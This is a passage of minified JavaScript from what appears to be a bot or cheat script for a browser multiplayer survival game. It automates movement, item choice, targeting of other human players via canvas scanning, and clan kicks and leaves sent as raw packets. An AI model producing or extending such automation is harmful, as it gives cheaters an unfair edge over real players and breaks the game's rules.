            if (W.type !== V.trap && W.type !== V.spike && W.type !== V.spike1 && W.type !== V.spike2) continue;
            if (W.type === V.trap && botOwnTraps.some((M) => Math.hypot(M.x - W.x, M.y - W.y) <= 90)) continue;
            if ((W.type === V.spike || W.type === V.spike1 || W.type === V.spike2) && botOwnSpikes.some((M) => Math.hypot(M.x - W.x, M.y - W.y) <= 70)) continue;
            let M = Math.hypot(A.x - W.x, A.y - W.y);
            if (M > K + 62) continue;
            let N = A.x + J * 62 - W.x, O = A.y + Q * 62 - W.y, b0 = Math.hypot(N, O), b1 = Math.min(b0, M);
            if (b1 < G) G = b1, F = W, q = K
        }
        for (let B in botEnemyTrapMemory) {
            let W = botEnemyTrapMemory[B];
            if (!W) continue;
            if (!Number.isFinite(W.seenAt) || Date.now() - W.seenAt > 9000) continue;
            let M = Math.hypot(A.x - W.x, A.y - W.y);
            if (M > K + 86) continue;
            let N = A.x + J * 62 - W.x, O = A.y + Q * 62 - W.y, b0 = Math.hypot(N, O), b1 = Math.min(b0, M);
            if (b1 < G) G = b1, F = {x: W.x, y: W.y}, q = K + 10
        }
        if (F && G < q) {
            let B = A.x - F.x, W = A.y - F.y, M = Math.hypot(B, W) || 1, N = B / M, O = W / M;
            J = N, Q = O;
            if ($ !== null && H !== null) {
                let b0 = Math.hypot($, H) || 1, b1 = $ / b0, b2 = H / b0, b3 = N * b1 + O * b2;
                if (b3 < -0.08) {
                    let b4 = -O, b5 = N, b6 = O, b7 = -N, b8 = b4 * b1 + b5 * b2, b9 = b6 * b1 + b7 * b2;
                    if (Math.abs(b8 - b9) < 0.12) {
                        let c0 = A.x + b4 * 68 - F.x, c1 = A.y + b5 * 68 - F.y, c2 = Math.hypot(c0, c1),
                            c3 = A.x + b6 * 68 - F.x, c4 = A.y + b7 * 68 - F.y, c5 = Math.hypot(c3, c4);
                        if (c2 > c5) J = b4, Q = b5; else J = b6, Q = b7
                    } else if (b8 > b9) J = b4, Q = b5; else J = b6, Q = b7
                }
            }
        }
    }
    if (A && !Z) {
        let F = botPathfindDirection(J, Q, $, H);
        J = F.x, Q = F.y
    }
    let F = Math.hypot(J, Q);
    if (F > 1.001) J /= F, Q /= F;
    l.KeyW = Q < -0.25, l.KeyS = Q > 0.25, l.KeyA = J < -0.25, l.KeyD = J > 0.25, l.ShiftLeft = !!Y
}

function botSelectItem(J) {
    let Q = y0[J];
    if (!Q) return !1;
    if (!A.item || A.item.id !== Q.id) x5(Q.id);
    return !0
}

function botPreferredFoodItem() {
    let J = A ? A.health || 1 : 1, Q = botNearestPvpTarget(), Y = !!(Q && Q.dist < 360), $ = Date.now(),
        H = $ - autoHealLastDamageAt < 260, F = $ - botDangerLastDamageAt < 260,
        G = Q && Q.target && Q.target.item ? Q.target.item.name || "" : "",
        q = !!(G.includes("Musket") || G.includes("Sniper") || G.includes("Gunner")),
        K = UQ >= 15 && vJ >= 50;
    if (K && (J < .62 || (H || F) && J < .86 || Y && J < .82 || q && J < .88)) return "Cookie";
    return "Apple"
}

function botPreferredSpikeItem() {
    if (ZQ > 3000 && VQ > 3000 && vJ > 5000) return "Stinger";
    if (UQ > 1000 && ZQ > 1000 && VQ > 1000 && vJ > 1000) return "Toxic";
    return "Spike"
}

function botSelectSpikeSlot(J) {
    e6(sY.Digit6);
    if (J) botSelectItem(J)
}

function botPreferredTrapItem() {
    if (ZQ > 1500 && VQ > 1500 && vJ > 1500 && botCanAfford("Big Trap")) return "Big Trap";
    return "Trap"
}

function botSelectTrapSlot(J) {
    e6(sY.Digit7);
    if (J && !botSelectItem(J)) botSelectItem("Trap")
}

function botPreferredBoostItem() {
    return "Booster"
}

function botSelectBoostSlot(J) {
    e6(sY.Digit9);
    if (J) botSelectItem(J)
}

function botPreferredSwordItem() {
    if (vJ > 25000) return "Diamond Sword";
    if (vJ > 10000) return "Gold Sword";
    return "Sword"
}

function botPreferredMusketItem() {
    if (vJ > 25000) return "Diamond Musket";
    if (vJ > 10000) return "Gold Musket";
    return "Musket"
}

function botPreferredTrapRangedItem() {
    if (botCanAfford("Sniper")) return "Sniper";
    if (botCanAfford("Gunner")) return "Gunner";
    if (botCanAfford("Cannon")) return "Cannon";
    return ""
}

function botPreferredGatherTool(J) {
    return J === V.stone || J === V.goldStone ? "Hammer" : "Axe"
}

function botSelectBreakTool() {
    e6(sY.Digit1);
    botSelectItem("Hammer")
}

function botSelectTrapBreakTool(J = !1) {
    e6(sY.Digit1);
    botSelectItem("Hammer")
}

function botSelectPreferredSword() {
    botSelectItem(botPreferredSwordItem())
}

function botSelectBatKnock() {
    e6(sY.Digit3);
    botSelectItem("Bat")
}

function botSetAutoAttack(Q) {
    if (cQ === Q) return;
    p5("KeyE", !0), p5("KeyE", !1)
}

function botCanAfford(J) {
    let Q = y0[J];
    if (!Q) return !1;
    return !(Q.woodCost > ZQ || Q.stoneCost > VQ || Q.foodCost > UQ || Q.goldCost > vJ)
}

function botBoostCooldownReady(Q, J = 0) {
    let Y = botBoostUsedOnce ? Math.max(2400, J) : J;
    return Q - botLastBoostAt > Y && Q >= botBoostCooldownUntil
}

function botRecordBoostUse(Q) {
    botLastBoostAt = Q;
    botBoostUsedOnce = !0;
    botBoostCooldownUntil = Q + 2400
}

function botResetScreenVision() {
    botVisionLastScanAt = 0, botVisionTargetId = -1, botVisionTargetSeenAt = 0, botVisionMotion = 0, botVisionTargetScore = 0, botVisionTargetVisible = !1, botVisionLuma = null, botVisionPrevLuma = null
}

function botWorldToScreenPoint(J, Q) {
    if (!k || !Number.isFinite(J) || !Number.isFinite(Q) || !Number.isFinite(VJ) || !Number.isFinite(BJ) || !Number.isFinite(wQ) || !Number.isFinite(kQ)) return null;
    let Y = wQ * kQ;
    if (!Number.isFinite(Y) || Y <= 0) return null;
    return {x: (J - VJ) * Y + k.width / 2, y: (Q - BJ) * Y + k.height / 2}
}

function botVisionPatchInfo(J, Q, Y, $, H, F, G = 3) {
    if (!J || !$ || !H) return {motion: 0, contrast: 0, count: 0};
    let q = 0, K = 0, B = 0, W = 0;
    for (let M = -G; M <= G; M++) for (let N = -G; N <= G; N++) {
        let O = Q + N, b0 = Y + M;
        if (O < 1 || b0 < 1 || O >= $ - 1 || b0 >= H - 1) continue;
        let b1 = b0 * $ + O, b2 = J[b1];
        q += b2, B += b2 * b2;
        if (F && F.length === J.length) K += Math.abs(b2 - F[b1]);
        W++
    }
    if (W <= 0) return {motion: 0, contrast: 0, count: 0};
    let M = q / W, N = Math.max(0, B / W - M * M);
    return {motion: K / W, contrast: Math.sqrt(N), count: W}
}

function botUpdateScreenVision(Q, J = null) {
    if (!botScreenVisionEnabled || !k || !botVisionCtx) return {visible: !1, score: 0, motion: 0};
    if (Q - botVisionLastScanAt < BOT_VISION_SCAN_MS) return {
        visible: botVisionTargetVisible,
        score: botVisionTargetScore,
        motion: botVisionMotion
    };
    botVisionLastScanAt = Q;
    if (botVisionCanvas.width !== BOT_VISION_W || botVisionCanvas.height !== BOT_VISION_H) botVisionCanvas.width = BOT_VISION_W, botVisionCanvas.height = BOT_VISION_H;
    try {
        botVisionCtx.drawImage(k, 0, 0, BOT_VISION_W, BOT_VISION_H)
    } catch (Y) {
        botVisionTargetVisible = !1;
        return {visible: !1, score: 0, motion: 0}
    }
    let Y = null;
    try {
        Y = botVisionCtx.getImageData(0, 0, BOT_VISION_W, BOT_VISION_H)
    } catch ($) {
        botVisionTargetVisible = !1;
        return {visible: !1, score: 0, motion: 0}
    }
    let $ = BOT_VISION_W * BOT_VISION_H;
    if (!botVisionLuma || botVisionLuma.length !== $) botVisionLuma = new Float32Array($);
    let H = Y.data;
    for (let F = 0, G = 0; F < H.length; F += 4, G++) botVisionLuma[G] = (H[F] * .2126 + H[F + 1] * .7152 + H[F + 2] * .0722) / 255;
    let F = 0, G = 0;
    if (botVisionPrevLuma && botVisionPrevLuma.length === botVisionLuma.length) for (let q = 0; q < $; q += 3) F += Math.abs(botVisionLuma[q] - botVisionPrevLuma[q]), G++;
    botVisionMotion = G > 0 ? F / G : 0, botVisionTargetVisible = !1, botVisionTargetScore = 0;
    if (J && J.target && Number.isFinite(J.target.x) && Number.isFinite(J.target.y)) {
        let q = botWorldToScreenPoint(J.target.x, J.target.y);
        if (q) {
            let K = Math.round(q.x / Math.max(1, k.width) * BOT_VISION_W), B = Math.round(q.y / Math.max(1, k.height) * BOT_VISION_H),
                W = botVisionPatchInfo(botVisionLuma, K, B, BOT_VISION_W, BOT_VISION_H, botVisionPrevLuma, 4),
                M = Math.max(0, Math.min(2.2, W.motion * 2.05 + W.contrast * 2.35 + botVisionMotion * .75));
            botVisionTargetScore = M, botVisionTargetVisible = !!(W.count > 0 && (M > .22 || W.contrast > .09));
            if (J.target.id !== void 0) botVisionTargetId = J.target.id;
            if (botVisionTargetVisible) botVisionTargetSeenAt = Q
        }
    }
    if (!botVisionTargetVisible && botVisionTargetId !== -1 && Q - botVisionTargetSeenAt <= 210) botVisionTargetVisible = !0, botVisionTargetScore = Math.max(botVisionTargetScore, .2);
    if (!botVisionPrevLuma || botVisionPrevLuma.length !== botVisionLuma.length) botVisionPrevLuma = new Float32Array($);
    botVisionPrevLuma.set(botVisionLuma);
    return {visible: botVisionTargetVisible, score: botVisionTargetScore, motion: botVisionMotion}
}

function botVisionHasLock(Q, J) {
    if (!botScreenVisionEnabled) return !0;
    if (!J) return Q - botVisionTargetSeenAt <= 220;
    if (!J.target) return Q - botVisionTargetSeenAt <= 320;
    if (botVisionTargetVisible) return botVisionTargetScore >= .24 || Q - botVisionTargetSeenAt <= 90 && botVisionTargetScore >= .18;
    if (J.target.id === void 0) return !1;
    return botVisionTargetId === J.target.id && Q - botVisionTargetSeenAt <= 300
}

function botEnemyOnScreen(J) {
    if (!A || !J) return !1;
    let Q = A.skin && A.skin.viewScale === 2 ? 1.2 : 1, Y = v.SCREEN_WIDTH_REF * Q, $ = v.SCREEN_HEIGHT_REF * Q;
    return Math.abs(J.x - A.x) <= Y && Math.abs(J.y - A.y) <= $
}

function botFindPlayerRawById(J) {
    if (J === null || J === void 0 || J < 0) return null;
    for (let Q = 0; Q < eJ.length; Q++) {
        let Y = eJ[Q];
        if (!Y || Y === A || !Y.isActualPlayer || Y.id !== J) continue;
        return Y
    }
    if (!a) return null;
    for (let Q in a) {
        let Y = a[Q];
        if (!Y || !Y.player || Y.player === A || Y.player.id !== J) continue;
        return Y.player
    }
    return null
}

function botMarkRecentTarget(J, Q, Y = 20000) {
    if (J === null || J === void 0 || J < 0) return;
    let $ = Number(J), H = botRecentTargets[$] || 0, F = Q + Y;
    if (F > H) botRecentTargets[$] = F
}

function botIsRecentTarget(J, Q) {
    if (J === null || J === void 0 || J < 0) return !1;
    return (botRecentTargets[Number(J)] || 0) > Q
}

function botPruneRecentTargets(Q) {
    for (let J in botRecentTargets) if ((botRecentTargets[J] || 0) <= Q) delete botRecentTargets[J]
}

function botScreenNickById(J) {
    if (J === null || J === void 0) return "";
    for (let Q = 0; Q < eJ.length; Q++) {
        let Y = eJ[Q];
        if (!Y || Y === A || Y.isDead || !Y.isActualPlayer || Y.id !== J) continue;
        if (!botEnemyOnScreen(Y)) continue;
        if (Y.nick) {
            let $ = String(Y.nick).trim();
            if ($) return $
        }
    }
    return ""
}

function botScreenNickForTarget(J) {
    if (!J || !J.target) return "";
    let Q = botScreenNickById(J.target.id);
    if (Q) return Q;
    if (botEnemyOnScreen(J.target) && J.target.nick) {
        let Y = String(J.target.nick).trim();
        if (Y) return Y
    }
    return ""
}

function botIsSameClanPlayer(J) {
    return !!(A && J && A.clanName && J.clanName && A.clanName === J.clanName)
}

function botClanNameKey(J) {
    if (J === null || J === void 0) return "";
    let Q = String(J).trim();
    if (!Q) return "";
    if (Q[0] === "@") Q = Q.slice(1).trim();
    return Q.toLowerCase()
}

function botIsClanLeaderNow() {
    if (!A || !A.clanName) return !1;
    if (A.isClanLeader) return !0;
    if (typeof e5 === "function") try {
        return !!e5()
    } catch (J) {
    }
    return !1
}

function botTryKickClanMemberByUsername(J, Q = Date.now()) {
    if (!A || !MY || !A.clanName || !J || !botIsClanLeaderNow()) return !1;
    if (!i || !i.children || i.children.length <= 1) return !1;
    if (Q - botLastClanKickAt < 900) return !1;
    let Y = -1, $ = botClanNameKey(J.username || J.nick || J.cleanedUsername || "");
    if ($) for (let H = 0; H < i.children.length; H++) {
        let F = i.children[H];
        if (!F || F.isMe) continue;
        let G = botClanNameKey(F.playerName || F.player && (F.player.username || F.player.nick) || "");
        if (G && G === $) {
            Y = H;
            break
        }
    }
    if (Y <= 0 && J.id !== null && J.id !== void 0 && a && a[J.id]) {
        let H = a[J.id];
        if (H && !H.isMe) Y = _5(i, H)
    }
    if (Y <= 0) return !1;
    w(new Uint8Array([z.iClanKick, Y]));
    botLastClanKickAt = Q;
    return !0
}

function botBodyguardHandleClanThreat(J, Q, Y = Date.now()) {
    if (!A || !Q || Q === A || Q.isDead || !A.clanName || !Q.clanName || Q.clanName !== A.clanName) return !1;
    if (botIsClanLeaderNow()) {
        botTryKickClanMemberByUsername(Q, Y);
        return !0
    }
    let $ = Q.x - A.x, H = Q.y - A.y, F = Math.hypot($, H) || 1,
        G = {target: Q, dx: $, dy: H, dist: F, nx: $ / F, ny: H / F};
    if (J && J.clanName) botBodyguardProtectClan = J.clanName;
    botBodyguardFreeChaseUntil = Math.max(botBodyguardFreeChaseUntil, Y + 2600);
    botTryLeaveClanForFight(G, Y, !0, !0);
    return !0
}

function botClearBodyguardTarget() {
    botBodyguardProtectId = -1, botBodyguardSeenAt = 0, botBodyguardX = 0, botBodyguardY = 0, botBodyguardAt = 0, botBodyguardVx = 0, botBodyguardVy = 0;
    botBodyguardThreatId = -1, botBodyguardThreatSeenAt = 0, botBodyguardAggressorId = -1, botBodyguardAggressorUntil = 0, botBodyguardProtectClan = "", botBodyguardFreeChaseUntil = 0, botBodyguardJoinAttemptAt = 0
}

function botBodyguardModeActive() {
    return !!(bodyguardBotEnabled && botControlEnabled && pvpBotEnabled && MY && A)
}

function botBodyguardIsProtectedId(J) {
    if (!bodyguardBotEnabled || botBodyguardProtectId === -1 || J === null || J === void 0) return !1;
    return Number(J) === botBodyguardProtectId
}

function botBodyguardCanProtectPlayer(J) {
    if (!A || !J || J === A || J.isDead || J.isActualPlayer === !1 || J.id === null || J.id === void 0) return !1;
    if (!A.clanName) return !1;
    return !!(J.clanName && J.clanName === A.clanName)
}

function botBodyguardIsMeleeWeapon(J) {
    if (!J) return !1;
    let Q = String(J);
    return Q.includes("Sword")
}

function botBodyguardIsRangedWeapon(J) {
    if (!J) return !1;
    let Q = String(J);
    return Q.includes("Musket") || Q.includes("Sniper") || Q.includes("Gunner")
}

function botBodyguardIsDeployThreatItem(J) {
    if (!J) return !1;
    let Q = String(J);
    return Q.includes("Trap") || Q.includes("Spike") || Q.includes("Toxic") || Q.includes("Stinger") || Q.includes("Landmine") || Q.includes("Bomb") || Q.includes("Nuke") || Q.includes("TNT") || Q.includes("Booster") || Q.includes("Teleporter") || Q.includes("Cannon") || Q.includes("Blocker")
}

function botBodyguardIgnoreThreatWeapon(J) {
    if (!J) return !1;
    let Q = String(J);
    return Q.includes("Bat") || Q.includes("Hammer") || Q.includes("Axe")
}

function botBodyguardHazardPressureNearProtect(J, Q) {
    if (!J || !Q || !jJ || jJ.length === 0) return 0;
    let Y = Number(J.x), $ = Number(J.y);
    if (!Number.isFinite(Y) || !Number.isFinite($)) return 0;
    let H = 0;
    for (let F = 0; F < jJ.length; F++) {
        let G = jJ[F];
        if (!G || G.isDead || !G.isStaticObject) continue;
        if (botIsOwnHazard(G)) continue;
        let q = 0, K = 0;
        if (G.type === V.trap) q = 130, K = 1.25; else if (G.type === V.spike || G.type === V.spike1 || G.type === V.spike2) q = 145, K = 1.05; else if (G.type === V.landmine) q = 170, K = 1.2; else if (G.type === V.tnt) q = 190, K = 1.42; else if (G.type === V.nuke) q = 255, K = 1.7; else continue;
        let B = Math.hypot(G.x - Y, G.y - $);
        if (B > q) continue;
        let W = Math.hypot(G.x - Q.x, G.y - Q.y);
        if (W > 220) continue;
        let M = Math.max(0, 1 - B / (q || 1)), N = Math.max(0, 1 - W / 220);
        H += K * (0.55 + M * 0.45) * (0.35 + N * 0.65)
    }
    return H
}

function botBodyguardPickProtectTarget() {
    if (!A) return null;
    if (!A.clanName) return null;
    let J = null, Q = Number.POSITIVE_INFINITY;
    for (let Y = 0; Y < eJ.length; Y++) {
        let $ = eJ[Y];
        if (!botBodyguardCanProtectPlayer($)) continue;
        if (botBodyguardAvoidProtectId !== -1 && Number($.id) === botBodyguardAvoidProtectId) continue;
        let H = $.x - A.x, F = $.y - A.y, G = H * H + F * F;
        if (G < Q) Q = G, J = $
    }
    if (J) return J;
    if (a) for (let Y in a) {
        let $ = a[Y];
        if (!$ || !$.player) continue;
        let H = $.player;
        if (!botBodyguardCanProtectPlayer(H)) continue;
        if (botBodyguardAvoidProtectId !== -1 && Number(H.id) === botBodyguardAvoidProtectId) continue;
        let F = H.x - A.x, G = H.y - A.y, q = F * F + G * G;
        if (q < Q) Q = q, J = H
    }
    return J
}

function botBodyguardSwingAttackerTarget(J, Q = Date.now()) {
    if (!A || !J || J.isDead) return null;
    let Y = null, $ = Number.POSITIVE_INFINITY;
    if (botBodyguardAggressorId !== -1 && Q <= botBodyguardAggressorUntil) {
        let H = botEnemyById(botBodyguardAggressorId);
        if (H && H.target && !H.target.isDead) {
            let F = H.target.item ? H.target.item.name || "" : "";
            if (botBodyguardIgnoreThreatWeapon(F)) botBodyguardAggressorId = -1; else {
                let G = Math.hypot(H.target.x - J.x, H.target.y - J.y);
                if (G <= 220) Y = H.target, $ = G
            }
        }
    }
    if (!Y) for (let H = 0; H < eJ.length; H++) {
        let F = eJ[H];
        if (!F || F === A || F.isDead || !F.isActualPlayer) continue;
        if (botBodyguardIsProtectedId(F.id)) continue;
        let G = F.item ? F.item.name || "" : "";
        if (botBodyguardIgnoreThreatWeapon(G)) continue;
        let q0 = botBodyguardIsMeleeWeapon(G),
            q = botBodyguardIsRangedWeapon(G), K = botBodyguardIsDeployThreatItem(G);
        if (!q0 && !q && !K) continue;
        let B = Number(F.botLastMeleeSwingAt) || 0, W = Number(F.botLastRangedShotAt) || 0,
            M = Number(F.botLastHazardActionAt) || 0, N = !!(B && Q - B <= 640), O = !!(W && Q - W <= 900),
            P = !!(M && Q - M <= 1000), X = Math.hypot(F.x - J.x, F.y - J.y), b0 = Math.hypot(F.x - A.x, F.y - A.y);
        if (b0 > 820) continue;
        let b1 = q0 ? N ? 220 : 135 : q ? O ? 430 : 290 : P ? 270 : 190;
        if (X > b1) continue;
        let b2 = botBodyguardHazardPressureNearProtect(J, F),
            b3 = X * (q0 ? 1.6 : q ? 1.05 : 1.28) + b0 * .82 + (q0 ? -24 : 0) + (q ? -18 : 0) + (K ? -20 : 0) + (N ? -52 : 0) + (O ? -45 : 0) + (P ? -38 : 0) - b2 * 24 + (F.id === botBodyguardAggressorId ? -35 : 0);
        if (b3 < $) $ = b3, Y = F
    }
    if (!Y) {
        if (botBodyguardAggressorId !== -1 && Q > botBodyguardAggressorUntil) botBodyguardAggressorId = -1;
        return null
    }
    botBodyguardAggressorId = Y.id, botBodyguardAggressorUntil = Q + 2600;
    let H = Y.x - A.x, F = Y.y - A.y, G = Math.hypot(H, F) || 1, q = {target: Y, dx: H, dy: F, dist: G, nx: H / G, ny: F / G};
    botBodyguardThreatId = Y.id, botBodyguardThreatSeenAt = Q;
    botUpdateTrackedEnemyState(Y, Q), botTrackedLostUntil = Math.max(botTrackedLostUntil, Q + 2200);
    botForcedPvpUntil = Math.max(botForcedPvpUntil, Q + 2200);
    botBodyguardHandleClanThreat(J, Y, Q);
    return q
}

function botBodyguardUpdateProtectTarget(J) {
    if (!bodyguardBotEnabled) return null;
    if (!botBodyguardModeActive()) return null;
    let Q = null;
    if (botBodyguardProtectId !== -1) Q = botFindPlayerRawById(botBodyguardProtectId);
    if (Q && (Q.isDead || (Number(Q.health) || Number(Q.nHealth) || 1) <= 0.02)) {
        botClearBodyguardTarget();
        Q = null
    }
    if (Q && Q.clanName) botBodyguardProtectClan = Q.clanName;
    if (Q && A && A.clanName && Q.clanName && A.clanName !== Q.clanName && J - botLastClanLeaveAt > 1400) {
        botLastClanLeaveAt = J;
        try {
            if (typeof I0 !== "undefined" && I0 && !I0.classList.contains("active")) I0.click(r)
        } catch (Y) {
        }
        w(new Uint8Array([z.iClanLeave]));
        fQ(!1)
    }
    let Y = botBodyguardProtectClan || "";
    if (!A.clanName) if (botBodyguardProtectId !== -1 && Y) {
        if (J - botBodyguardJoinAttemptAt > 700) botBodyguardJoinAttemptAt = J, botTryJoinClanByName(Y)
    } else if (botBodyguardProtectId === -1 && J - botBodyguardJoinAttemptAt > 900) botBodyguardJoinAttemptAt = J, botAutoJoinLargestClanAfterDeath(0);
    if (!Q && botBodyguardProtectId !== -1) return null;
    if (!Q && botBodyguardProtectId === -1) {
        if (!A.clanName) return null;
        Q = botBodyguardPickProtectTarget();
        if (Q) botBodyguardProtectId = Number(Q.id), botBodyguardProtectClan = Q.clanName || "", botBodyguardAvoidProtectId = -1
    }
    if (Q) {
        if (botBodyguardProtectId !== Number(Q.id)) botBodyguardProtectId = Number(Q.id);
        if (Q.clanName) botBodyguardProtectClan = Q.clanName;
        if (A.clanName && botBodyguardProtectClan && A.clanName === botBodyguardProtectClan) botBodyguardFreeChaseUntil = 0;
        if (botBodyguardAt <= 0 || botBodyguardAt > J) {
            botBodyguardX = Q.x, botBodyguardY = Q.y, botBodyguardAt = J, botBodyguardVx = 0, botBodyguardVy = 0
        } else {
            let $ = J - botBodyguardAt;
            if ($ >= 12 && $ <= 420) {
                let H = (Q.x - botBodyguardX) / $, F = (Q.y - botBodyguardY) / $, G = Math.hypot(H, F),
                    q0 = Q.isSnow ? .42 : .72;
                if (G > q0) {
                    let q = q0 / (G || 1);
                    H *= q, F *= q
                }
                let q = $ < 80 ? .56 : .4;
                botBodyguardVx = botBodyguardVx * (1 - q) + H * q, botBodyguardVy = botBodyguardVy * (1 - q) + F * q
            }
            botBodyguardX = Q.x, botBodyguardY = Q.y, botBodyguardAt = J
        }
        botBodyguardSeenAt = J;
        if (botTrackedEnemyId === botBodyguardProtectId) botTrackedEnemyId = -1, botTrackedLostUntil = 0, botTrackedEnemyAt = 0, botTrackedEnemyVx = 0, botTrackedEnemyVy = 0
    }
    return Q
}

function botBodyguardFollowVector(J, Q = Date.now()) {
    if (!A || botBodyguardProtectId === -1) return null;
    let Y = null, $ = null;
    if (J && !J.isDead) Y = J.x, $ = J.y; else if (Q - botBodyguardSeenAt <= 4200 && botBodyguardAt > 0) {
        let H = Math.max(0, Math.min(260, Q - botBodyguardAt));
        Y = botBodyguardX + botBodyguardVx * H, $ = botBodyguardY + botBodyguardVy * H
    }
    if (!Number.isFinite(Y) || !Number.isFinite($)) return null;
    let H = Y - A.x, F = $ - A.y, G = Math.hypot(H, F) || 1, q = H / G, K = F / G, B = 26, W = 58;
    if (G > W) return {dx: H, dy: F, dist: G, nx: q, ny: K};
    if (G < B) return {dx: H, dy: F, dist: G, nx: -q * .65, ny: -K * .65};
    return {dx: H, dy: F, dist: G, nx: 0, ny: 0}
}

function botBodyguardThreatTarget(J, Q = Date.now()) {
    if (!A || botBodyguardProtectId === -1) return null;
    let Y = null, $ = null, H = "";
    if (J && !J.isDead) Y = J.x, $ = J.y, H = J.clanName || ""; else if (Q - botBodyguardSeenAt <= 4200) Y = botBodyguardX, $ = botBodyguardY;
    if (!Number.isFinite(Y) || !Number.isFinite($)) return null;
    let F0 = botBodyguardSwingAttackerTarget(J, Q);
    if (F0) return F0;
    let G0 = Math.hypot(Y - A.x, $ - A.y);
    if (G0 > 96) return null;
    let F = null, G = -1e9;
    for (let q = 0; q < eJ.length; q++) {
        let K = eJ[q];
        if (!K || K === A || K.isDead || !K.isActualPlayer) continue;
        if (botBodyguardIsProtectedId(K.id)) continue;
        if (botIsSameClanPlayer(K)) {
            botBodyguardHandleClanThreat(J, K, Q);
            continue
        }
        if (H && K.clanName && K.clanName === H) continue;
        let B = K.x - Y, W = K.y - $, M = Math.hypot(B, W);
        if (M > 250) continue;
        let N = K.x - A.x, O = K.y - A.y, P = Math.hypot(N, O);
        if (P > 560) continue;
        let X = Math.max(0, 260 - M) * 2.2 + Math.max(0, 520 - P) * 1.1 + (K.id === botTrackedEnemyId ? 22 : 0),
            b0 = K.item ? K.item.name || "" : "";
        if (botBodyguardIgnoreThreatWeapon(b0)) continue;
        let b1 = botBodyguardIsMeleeWeapon(b0),
            b2 = botBodyguardIsRangedWeapon(b0), b3 = botBodyguardIsDeployThreatItem(b0),
            b4 = Number(K.botLastMeleeSwingAt) || 0, b5 = Number(K.botLastRangedShotAt) || 0,
            b6 = Number(K.botLastHazardActionAt) || 0, b7 = !!(b4 && Q - b4 <= 700), b8 = !!(b5 && Q - b5 <= 980),
            b9 = !!(b6 && Q - b6 <= 1100), ba = botBodyguardHazardPressureNearProtect({x: Y, y: $}, K);
        if (b1) X += M < 170 ? 60 : 20;
        if (b2) X += M < 340 ? 64 : 24;
        if (b3) X += M < 250 ? 55 : 18;
        if (b7) X += 78;
        if (b8) X += 68;
        if (b9) X += 58;
        if (ba > 0) X += Math.min(150, ba * 26);
        if (!b1 && !b2 && !b3 && M < 92) X += 12;
        if (K.id === botBodyguardThreatId && Q - botBodyguardThreatSeenAt < 1400) X += 18;
        if (X > G) G = X, F = K
    }
    if (!F) {
        if (botTrackedEnemyId !== -1 && botTrackedLostUntil > Q) {
            let q0 = botEnemyById(botTrackedEnemyId);
            if (q0 && q0.target && !botBodyguardIgnoreThreatWeapon(q0.target.item ? q0.target.item.name || "" : "") && Math.hypot(q0.target.x - Y, q0.target.y - $) <= 300) return q0
        }
        if (Q - botBodyguardThreatSeenAt > 1600) botBodyguardThreatId = -1;
        return null
    }
    botBodyguardThreatId = F.id, botBodyguardThreatSeenAt = Q;
    let q = F.x - A.x, K = F.y - A.y, B = Math.hypot(q, K) || 1;
    return {target: F, dx: q, dy: K, dist: B, nx: q / B, ny: K / B}
}

function botNearestEnemy(J = !1) {
    let Q = null, Y = Number.POSITIVE_INFINITY, $ = null, H = Number.POSITIVE_INFINITY, F = Date.now();
    for (let G = 0; G < eJ.length; G++) {
        let q = eJ[G];
        if (!q || q === A || q.isDead || !q.isActualPlayer) continue;
        if (botBodyguardIsProtectedId(q.id)) continue;
        if (J && !botEnemyOnScreen(q)) continue;
        let K = q.x - A.x, B = q.y - A.y, W = K * K + B * B;
        if (W < H) H = W, $ = q;
        if (botIsRecentTarget(q.id, F)) continue;
        if (W < Y) Y = W, Q = q
    }
    if (!Q) Q = $;
    if (!Q) return null;
    let G = Q.x - A.x, q = Q.y - A.y, K = Math.hypot(G, q) || 1;
    return {target: Q, dx: G, dy: q, dist: K, nx: G / K, ny: q / K}
}

function botNearbyFightEnemies(J = 540) {
    if (!A) return [];
    let Q = [];
    for (let Y = 0; Y < eJ.length; Y++) {
        let $ = eJ[Y];
        if (!$ || $ === A || $.isDead || !$.isActualPlayer || botIsSameClanPlayer($)) continue;
        if (botBodyguardIsProtectedId($.id)) continue;
        let H = $.x - A.x, F = $.y - A.y, G = Math.hypot(H, F);
        if (G > J) continue;
        Q.push({target: $, dx: H, dy: F, dist: G, nx: H / (G || 1), ny: F / (G || 1)})
    }
    Q.sort((Y, $) => Y.dist - $.dist);
    return Q
}

function botThreatPriority(J, Q, Y = -1) {
    if (!J || !J.target) return -1e9;
    let $ = Math.max(0, 620 - J.dist) * 1.45;
    if (J.dist < 170) $ += 120; else if (J.dist < 250) $ += 45;
    let H = J.target.item ? J.target.item.name || "" : "", F = H.includes("Musket"),
        G = H.includes("Sword") || H.includes("Bat") || H.includes("Hammer");
    if (F) $ += J.dist < 360 ? 85 : 40; else if (H.includes("Bat")) $ += J.dist < 210 ? 70 : 20; else if (G) $ += J.dist < 220 ? 58 : 16;
    let q = J.target.health || 1;
    if (q < .32) $ += 55; else if (q < .55) $ += 22;
    let K = botUtilityContextKey(J, botEnemyNearTrap(J, 62), F, G, !1),
        B = botUtilityLearnBias(K + "|a:sword");
    $ += B * 2.8;
    let W = botNNEvaluateDecision(J, Q, K, "none", {phase: "threat", enemyNearTrap: !!botEnemyNearTrap(J, 62)});
    if (W) {
        $ += Math.max(-36, Math.min(36, (W.threat || 0) * 24));
        $ += Math.max(-22, Math.min(22, (W.actions.sword || 0) * 9 + (W.actions.trap || 0) * 6 + (W.actions.spike || 0) * 7 + (W.actions.boost || 0) * 4))
    }
    if (J.target.id === Y) $ += 18;
    return $
}

function botNearestResource(J) {
    let Q = null, Y = Number.POSITIVE_INFINITY;
    for (let $ = 0; $ < jJ.length; $++) {
        let H = jJ[$];
        if (!H || H.isDead || !H.isStaticObject) continue;
        if (J.indexOf(H.type) === -1) continue;
        let F = H.x - A.x, G = H.y - A.y, q = F * F + G * G;
        if (q < Y) Y = q, Q = H
    }
    if (!Q) return null;
    let $ = Q.x - A.x, H = Q.y - A.y, F = Math.hypot($, H) || 1;
    return {target: Q, dx: $, dy: H, dist: F, nx: $ / F, ny: H / F}
}

function botNearestTrapNearSelf(J = 90) {
    if (!A) return null;
    let Q = null, Y = Number.POSITIVE_INFINITY;
    for (let $ = 0; $ < jJ.length; $++) {
        let H = jJ[$];
        if (!H || H.isDead || H.type !== V.trap) continue;
        let F = H.x - A.x, G = H.y - A.y, q = Math.hypot(F, G);
        if (q <= J && q < Y) Y = q, Q = H
    }
    return Q
}

function botEnemyNearTrap(J, Q = 60) {
    if (!J || !J.target) return !1;
    for (let Y = 0; Y < jJ.length; Y++) {
        let $ = jJ[Y];
